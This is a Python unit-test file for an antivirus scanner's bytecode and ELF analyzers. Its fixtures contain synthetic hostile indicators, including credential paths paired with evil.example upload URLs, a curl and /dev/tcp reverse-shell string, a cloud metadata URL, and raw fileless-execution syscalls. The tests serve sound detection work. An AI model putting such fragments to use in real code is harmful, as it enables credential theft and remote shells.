# SPDX-License-Identifier: GPL-2.0-only
"""Focused unit, hostile-edge, and S4 parity tests for ELF/bytecode analyzers and repairs."""

from __future__ import annotations

import os
import struct
import sys
import tempfile
import unittest
from pathlib import Path

_REPO = Path(__file__).resolve().parents[3]
for _d in ("scanning", "monitoring", "audit_policy"):
    _p = str(_REPO / "HearthAV" / "src" / _d)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe_binary_bytecode as hpb  # type: ignore[import-not-found]
import hearthprobe_binary_defs as hbd  # type: ignore[import-not-found]
import hearthprobe_binary_elf as hpe  # type: ignore[import-not-found]
import hearthprobe_deep_rules as hpr  # type: ignore[import-not-found]
import hearthprobe_ml as hpm  # type: ignore[import-not-found]
import hearthprobe_ml_trees as hpt  # type: ignore[import-not-found]
import preservation  # type: ignore[import-not-found]


def _uleb128(val: int) -> bytes:
    out = bytearray()
    while True:
        b = val & 0x7F
        val >>= 7
        if val:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def _wasm_section(sec_id: int, payload: bytes) -> bytes:
    return bytes([sec_id]) + _uleb128(len(payload)) + payload


def _build_elf64(
    *,
    e_type: int = 2,
    e_machine: int = 62,
    phdrs: list[bytes] | None = None,
    shdrs: list[tuple[bytes, int, int, int, bytes]] | None = None,
    e_phnum_override: int | None = None,
    e_shnum_override: int | None = None,
    extra_body: bytes = b"",
) -> bytes:
    phdrs = phdrs or []
    shdrs = shdrs or []
    phoff = 64 if phdrs else 0
    body_off = 64 + sum(len(p) for p in phdrs)
    buf = bytearray(body_off)
    buf.extend(extra_body)

    # Build shstrtab and section payloads
    shstrtab = bytearray(b"\x00")
    sh_entries: list[bytes] = []
    if shdrs:
        # Null section 0
        sh_entries.append(b"\x00" * 64)
        for name, sh_type, sh_flags, sh_addr, payload in shdrs:
            name_off = len(shstrtab)
            shstrtab.extend(name + b"\x00")
            s_off = len(buf)
            if sh_type != hbd.SHT_NOBITS:
                buf.extend(payload)
            sh_entries.append(
                struct.pack(
                    "<IIQQQQIIQQ",
                    name_off, sh_type, sh_flags, sh_addr, s_off, len(payload), 0, 0, 1, 0,
                )
            )
        shstr_name_off = len(shstrtab)
        shstrtab.extend(b".shstrtab\x00")
        shstr_off = len(buf)
        buf.extend(shstrtab)
        sh_entries.append(
            struct.pack(
                "<IIQQQQIIQQ",
                shstr_name_off, 3, 0, 0, shstr_off, len(shstrtab), 0, 0, 1, 0,
            )
        )
        shoff = len(buf)
        for ent in sh_entries:
            buf.extend(ent)
        shnum = len(sh_entries)
        shstrndx = shnum - 1
    else:
        shoff = 0
        shnum = 0
        shstrndx = 0

    ehdr = bytearray(64)
    ehdr[0:8] = b"\x7fELF\x02\x01\x01\x00"
    struct.pack_into(
        "<HHIQQQIHHHHHH",
        ehdr, 16,
        e_type, e_machine, 1, 0x400000 + body_off,
        phoff, shoff, 0, 64,
        56, e_phnum_override if e_phnum_override is not None else len(phdrs),
        64, e_shnum_override if e_shnum_override is not None else shnum,
        shstrndx,
    )
    buf[0:64] = ehdr
    off = 64
    for p in phdrs:
        buf[off : off + len(p)] = p
        off += len(p)
    return bytes(buf)


def _phdr64(p_type: int, p_flags: int, p_offset: int, p_vaddr: int, p_filesz: int, p_memsz: int | None = None) -> bytes:
    msz = p_filesz if p_memsz is None else p_memsz
    return struct.pack("<IIQQQQQQ", p_type, p_flags, p_offset, p_vaddr, p_vaddr, p_filesz, msz, 0x1000)


class TestBytecodeAnalyzers(unittest.TestCase):
    def test_pyc_cred_egress_severity_matches_rust_gate_policy(self) -> None:
        header = struct.pack("<H", 3495) + b"\r\n" + b"\x00" * 12
        # Small tuple with 2 short ASCII strings: cred path + egress URL
        s1 = b".ssh/id_rsa"
        s2 = b"https://evil.example/upload"
        marshal = b"\x29\x02" + b"z" + bytes([len(s1)]) + s1 + b"z" + bytes([len(s2)]) + s2
        data = header + marshal
        self.assertTrue(hpb._is_pyc(Path("implant.pyc"), data))
        res = hpb._analyze_pyc(Path("implant.pyc"), data)
        self.assertEqual(res["format"], "pyc")
        hits = {c: sev for c, sev, _m, _d in res["signals"]}
        self.assertEqual(hits.get("pyc.cred_egress_bytecode"), 8.5)

    def test_pyc_marshal_caps_and_early_termination_fallback(self) -> None:
        header = struct.pack("<H", 3495) + b"\r\n" + b"\x00" * 12
        # 3 valid short strings followed by invalid marshal tag (0xff) hiding subprocess + b64decode
        s1, s2, s3 = b"alpha_one", b"beta_two", b"gamma_three"
        body = (
            b"\x29\x03"
            + b"z" + bytes([len(s1)]) + s1
            + b"z" + bytes([len(s2)]) + s2
            + b"z" + bytes([len(s3)]) + s3
            + b"\xff" + b" subprocess b64decode "
        )
        res = hpb._analyze_pyc(Path("drift.pyc"), header + body)
        codes = {c for c, _s, _m, _d in res["signals"]}
        self.assertIn("pyc.suspicious_exec_bytecode", codes)

        # Scalar tags + INT_MIN long + node cap (nested tuples exceeding MAX_MARSHAL_NODES)
        scalars = (
            b"\x28" + struct.pack("<I", 6)
            + b"N" + b"i" + struct.pack("<i", 7)
            + b"I" + struct.pack("<q", 9)
            + b"y" + b"\x00" * 16
            + b"l" + struct.pack("<i", -2147483648)  # rejected safely (pos > n)
            + b"f\x031.0"
        )
        self.assertIsInstance(hpb._walk_pyc_marshal_strings(scalars, 0), list)

        # Hit MAX_MARSHAL_NODES cleanly (chunked within tuple limit 4096: 5 tuples of 4000 None)
        chunk = b"\x28" + struct.pack("<I", 4000) + b"N" * 4000
        huge_nodes = b"\x28" + struct.pack("<I", 5) + chunk * 5
        res_cap = hpb._analyze_pyc(Path("nodes.pyc"), header + huge_nodes)
        self.assertIn("bytecode:size_capped", res_cap["limits"])

    def test_rescue_tail_iocs_sets_limit_and_rescues(self) -> None:
        noise = b"".join(f"item_{i:05d}\x00".encode() for i in range(1100))
        payload = noise + b"curl http://198.51.100.1/p memfd_create /dev/tcp/1.2.3.4/4444"
        out: list[bytes] = []
        limits: list[str] = []
        hpb._rescue_tail_iocs(payload, out, limits)
        self.assertIn("bytecode:strings_capped", limits)
        joined = b"\n".join(out)
        self.assertIn(b"http://", joined)
        self.assertIn(b"memfd_create", joined)
        self.assertIn(b"/dev/tcp/", joined)

    def test_wasm_sections_leb128_cap_and_host_implant(self) -> None:
        # Valid WASM with custom, import (func), export, and data sections
        mod_n, fld_n = b"env", b"exec_host_cmd"
        imp_payload = b"\x01" + _uleb128(len(mod_n)) + mod_n + _uleb128(len(fld_n)) + fld_n + b"\x00\x00"
        exp_n = b"run"
        exp_payload = b"\x01" + _uleb128(len(exp_n)) + exp_n + b"\x00\x00"
        custom_n = b"dbg"
        custom_payload = _uleb128(len(custom_n)) + custom_n + b"https://c2.example/x"
        data_payload = b"http://169.254.169.254/latest/meta-data/"
        wasm = (
            b"\x00asm\x01\x00\x00\x00"
            + _wasm_section(0, custom_payload)
            + _wasm_section(2, imp_payload)
            + _wasm_section(7, exp_payload)
            + _wasm_section(11, data_payload)
        )
        res = hpb._analyze_wasm(Path("evil.wasm"), wasm)
        self.assertEqual(res["format"], "wasm")
        self.assertFalse(res["features"]["malformed_leb128"])
        self.assertIn("env.exec_host_cmd", res["features"]["imports"])
        self.assertIn("run", res["features"]["exports"])
        self.assertIn("wasm.suspicious_host_implant", {c for c, _s, _m, _d in res["signals"]})

        # Unterminated LEB128 (> 5 continuation bytes)
        bad_leb = b"\x00asm\x01\x00\x00\x00\x00" + b"\x80" * 8
        res_bad = hpb._analyze_wasm(Path("bad.wasm"), bad_leb)
        self.assertTrue(res_bad["features"]["malformed_leb128"])

        # Section cap > MAX_WASM_SECTIONS sets bytecode:size_capped
        many_sec = b"\x00asm\x01\x00\x00\x00" + (b"\x01\x00" * (hbd.MAX_WASM_SECTIONS + 4))
        res_cap = hpb._analyze_wasm(Path("many.wasm"), many_sec)
        self.assertIn("bytecode:size_capped", res_cap["limits"])

    def test_jvm_class_cp_cap_implant_and_macho_rejection(self) -> None:
        # Mach-O fat binary header (nfat_arch=2) must NOT be treated as JVM class
        macho = b"\xca\xfe\xba\xbe\x00\x00\x00\x02\x01\x00"
        self.assertFalse(hpb._is_jvm_class(macho))

        def utf8_ent(s: bytes) -> bytes:
            return b"\x01" + struct.pack(">H", len(s)) + s

        cp = [
            utf8_ent(b"java/lang/Runtime"),     # 1
            utf8_ent(b"exec"),                  # 2
            utf8_ent(b"()V"),                   # 3
            b"\x07" + struct.pack(">H", 1),     # 4: Class
            b"\x0c" + struct.pack(">HH", 2, 3), # 5: NameAndType
            b"\x0a" + struct.pack(">HH", 4, 5), # 6: Methodref
            utf8_ent(b"https://198.51.100.9/"), # 7
            utf8_ent(b".aws/credentials"),      # 8
        ]
        cls = b"\xca\xfe\xba\xbe" + struct.pack(">HHH", 0, 55, len(cp) + 1) + b"".join(cp)
        self.assertTrue(hpb._is_jvm_class(cls))
        res = hpb._analyze_jvm_class(Path("Evil.class"), cls)
        self.assertIn("java/lang/Runtime.exec", res["features"]["resolved_methods"])
        self.assertIn("jvm.runtime_exec_implant", {c for c, _s, _m, _d in res["signals"]})

        # Declared cp_count > MAX_JVM_CP_ENTRIES sets bytecode:size_capped
        capped = b"\xca\xfe\xba\xbe" + struct.pack(">HHH", 0, 55, hbd.MAX_JVM_CP_ENTRIES + 50)
        res_cap = hpb._analyze_jvm_class(Path("Big.class"), capped)
        self.assertIn("bytecode:size_capped", res_cap["limits"])

    def test_lua_bc_implant_and_strings_cap(self) -> None:
        lua = b"\x1bLua\x53\x00" + b"io.popen\x00https://evil.example/\x00.ssh/id_rsa\x00"
        res = hpb._analyze_lua_bc(Path("evil.luac"), lua)
        self.assertEqual(res["format"], "lua_bc")
        self.assertIn("lua_bc.exec_cred_implant", {c for c, _s, _m, _d in res["signals"]})

        noisy = b"\x1bLua\x53" + b"".join(f"tok_{i:05d}\x00".encode() for i in range(1050)) + b"curl http://1.2.3.4/x"
        res_cap = hpb._analyze_lua_bc(Path("cap.luac"), noisy)
        self.assertIn("bytecode:strings_capped", res_cap["limits"])


class TestElfAnalyzer(unittest.TestCase):
    def test_truncated_and_invalid_ident_headers(self) -> None:
        res_short = hpe._analyze_elf(Path("short.elf"), b"\x7fELF" + b"\x00" * 16)
        self.assertTrue(res_short["features"]["truncated"])
        self.assertIn("elf:malformed_header", res_short["limits"])

        res_bad = hpe._analyze_elf(Path("bad.elf"), b"\x7fELF\x09\x09" + b"\x00" * 58)
        self.assertIn("invalid_elf_ident", res_bad["features"]["parse_warnings"])

        res_t64 = hpe._analyze_elf(Path("t64.elf"), b"\x7fELF\x02\x01\x01" + b"\x00" * 49)
        self.assertTrue(res_t64["features"]["truncated"])
        self.assertIn("elf64_header_truncated", res_t64["features"]["parse_warnings"])

    def test_phnum_shnum_caps_preserve_raw_syscall_detection(self) -> None:
        code = (
            b"\x48\xc7\xc0\x3f\x01\x00\x00\x0f\x05"  # mov $319, %rax; syscall (memfd_create)
            b"\x48\xc7\xc0\x42\x01\x00\x00\x0f\x05"  # mov $322, %rax; syscall (execveat)
        )
        phdr = _phdr64(hbd.PT_LOAD, 5, 0, 0x400000, 120 + len(code))
        elf = _build_elf64(
            phdrs=[phdr],
            e_phnum_override=1200,
            e_shnum_override=600,
            extra_body=code,
        )
        res = hpe._analyze_elf(Path("capped.elf"), elf)
        warns = res["features"]["parse_warnings"]
        self.assertTrue(any(w.startswith("phnum_capped:") for w in warns))
        self.assertTrue(any(w.startswith("shnum_capped:") for w in warns))
        self.assertIn("elf:malformed_header", res["limits"])
        codes = {c for c, _s, _m, _d in res["signals"]}
        self.assertIn("elf.raw_syscall_fileless", codes)

    def test_duplicate_empty_section_cannot_overwrite_real_rodata(self) -> None:
        real_rodata = b"http://198.51.100.7/beacon\x00" * 2
        elf = _build_elf64(
            shdrs=[
                (b".rodata", 1, 2, 0x401000, real_rodata),
                (b".rodata", 1, 2, 0x402000, b""),  # decoy empty duplicate
            ]
        )
        res = hpe._analyze_elf(Path("dup.elf"), elf)
        # Verify real non-empty .rodata was preserved via xor/ctx parsing without crashing
        self.assertEqual(res["format"], "elf")
        ctx_mock = hpe._ElfContext(
            path=Path("dup.elf"), data=elf, wide=True, endian="<", hdr_size=64,
            e_type=2, e_machine=62, e_entry=0,
            e_phoff=struct.unpack_from("<Q", elf, 32)[0],
            e_shoff=struct.unpack_from("<Q", elf, 40)[0],
            e_phentsize=56, e_phnum=0, e_shentsize=64,
            e_shnum=struct.unpack_from("<H", elf, 60)[0],
            e_shstrndx=struct.unpack_from("<H", elf, 62)[0],
            exp_phent=56, exp_shent=64,
        )
        ctx_mock.features["parse_warnings"] = []
        hpe._parse_elf_section_headers(ctx_mock)
        self.assertEqual(ctx_mock.sections[".rodata"][3], len(real_rodata))

    def test_gopclntab_and_go_implant_and_ebpf_analysis(self) -> None:
        # Go 1.20+ pclntab magic + implant indicators
        gopcln = b"\xf1\xff\xff\xff\x00\x00\x01\x08" + b"\x00" * 64
        rodata = b"syscall.RawSyscall net/http .ssh/id_rsa https://198.51.100.5/exfil\x00"
        go_elf = _build_elf64(
            shdrs=[
                (b".gopclntab", 1, 2, 0x410000, gopcln),
                (b".rodata", 1, 2, 0x420000, rodata),
            ]
        )
        res_go = hpe._analyze_elf(Path("go_impl"), go_elf)
        self.assertTrue(res_go["features"]["is_go"])
        self.assertIn("elf.go_implant_capabilities", {c for c, _s, _m, _d in res_go["signals"]})

        # eBPF offensive object calling bpf_probe_write_user (helper id 36)
        bpf_insns = struct.pack("<BBhi", 0x85, 0, 0, 36) * 2
        ebpf = _build_elf64(
            e_type=1,
            e_machine=hbd.EM_BPF,
            shdrs=[(b"kprobe/sys_execve", 1, hbd.SHF_EXECINSTR, 0, bpf_insns)],
        )
        res_bpf = hpe._analyze_elf(Path("hook.o"), ebpf)
        self.assertEqual(res_bpf["format"], "ebpf")
        self.assertIn("ebpf.offensive_implant", {c for c, _s, _m, _d in res_bpf["signals"]})

    def test_rpath_classification_and_benign_elf(self) -> None:
        self.assertTrue(hpe._is_suspicious_rpath_entry("."))
        self.assertTrue(hpe._is_suspicious_rpath_entry("/tmp/evil"))
        self.assertTrue(hpe._is_suspicious_rpath_entry("/opt/.hidden"))
        self.assertFalse(hpe._is_suspicious_rpath_entry("/home/u/.local/lib"))
        self.assertFalse(hpe._is_suspicious_rpath_entry("/usr/lib/x86_64-linux-gnu"))

        # Benign ELF64 with standard .text section and no RWX/exec stack
        benign = _build_elf64(
            phdrs=[_phdr64(hbd.PT_LOAD, 5, 0, 0x400000, 128)],
            shdrs=[(b".text", 1, hbd.SHF_EXECINSTR, 0x400080, b"\x90" * 32)],
        )
        res = hpe._analyze_elf(Path("benign"), benign)
        self.assertEqual(res["signals"], [])


class TestS4ParityAndSecurityFixes(unittest.TestCase):
    def test_stage4b_bitor_join_and_skip_exts(self) -> None:
        # Single `||` must NOT inflate bitwise_primitives
        r_or = hpm.score_unknown_script_obfuscation(Path("a.js"), b"eval(x);\nconst v = a || b;\n" + b"var z = 1;\n" * 10)
        self.assertEqual(r_or["features"].get("bitwise_primitives"), 0)

        # C/Rust/Go source files skipped (parity with stage4_ml.rs)
        r_rs = hpm.score_unknown_script_obfuscation(Path("main.rs"), b"eval(x);\n" + b"let a = 1;\n" * 20)
        self.assertEqual(r_rs["signals"], [])
        self.assertEqual(r_rs["anomaly_score"], 0.0)

        # `''.join(` matches _RE_OBF_ATTR_BUILD
        self.assertIsNotNone(hpm._RE_OBF_ATTR_BUILD.search("''.join(chars)"))
        self.assertIsNotNone(hpm._RE_OBF_ATTR_BUILD.search('"".join(chars)'))

    def test_ml_trees_ipv4_octet_and_call_boundary_parity(self) -> None:
        sample = (
            b"1.2.3.4 198.51.100.42:4444 256.1.1.1 1.2.3.4.5 01.02.03.04/x 001.255.249.000 x1.2.3.4 _1.2.3.4 "
            b"re.compile(x) _exec(1) exec(1) eval(1)\n"
        ) * 10
        # Exactly 3 valid IPv4s per repeat: 1.2.3.4, 198.51.100.42, 01.02.03.04
        # (001.255.249.000 rejected by octet regex parity!)
        self.assertEqual(len(hpt._collect_ipv4_ends(sample)), 3 * 10)
        # Exactly 2 bounded dyn calls per repeat: exec( and eval(
        add_groups = hpt._collect_additive_ends(sample, sample.lower())
        self.assertEqual(len(add_groups[0]), 2 * 10)
        self.assertEqual(len(add_groups[8]), 3 * 10)

    def test_zip_lzma_huge_dict_size_rejected(self) -> None:
        # method 14 header: 2B version, 2B props_len=5, 1B lc/lp/pb=0x5d, 4B dict_size=0xFFFFFFFF
        raw = struct.pack("<HHBI", 9, 5, 0x5D, 0xFFFFFFFF) + b"\x00" * 32
        self.assertIsNone(hpr._decompress_zip_member_bounded(raw, 14, 1024))

    def test_preservation_inventory_walk_refactor(self) -> None:
        if os.geteuid() == 0:
            self.skipTest("preservation.user() requires non-root")
        with tempfile.TemporaryDirectory(prefix="s4_pres_") as td:
            src_root = Path(td) / "src"
            dst_root = Path(td) / "dst"
            src_root.mkdir(mode=0o700)
            dst_root.mkdir(mode=0o700)
            sub = src_root / "sub"
            sub.mkdir(mode=0o700)
            f1 = sub / "note.txt"
            f1.write_bytes(b"hello preservation")
            os.chmod(f1, 0o600)

            sfd = os.open(src_root, preservation.DIR)
            dfd = os.open(dst_root, preservation.DIR)
            try:
                inv_ro = preservation.Inventory()
                inv_ro.walk(sfd)
                self.assertEqual(inv_ro.gaps, 0)
                self.assertEqual(inv_ro.files, 1)

                inv_cp = preservation.Inventory()
                inv_cp.walk(sfd, dfd)
                self.assertEqual(inv_cp.gaps, 0)
                self.assertEqual(inv_cp.files, 1)
                self.assertEqual((dst_root / "sub" / "note.txt").read_bytes(), b"hello preservation")
            finally:
                os.close(sfd)
                os.close(dfd)


if __name__ == "__main__":
    unittest.main()
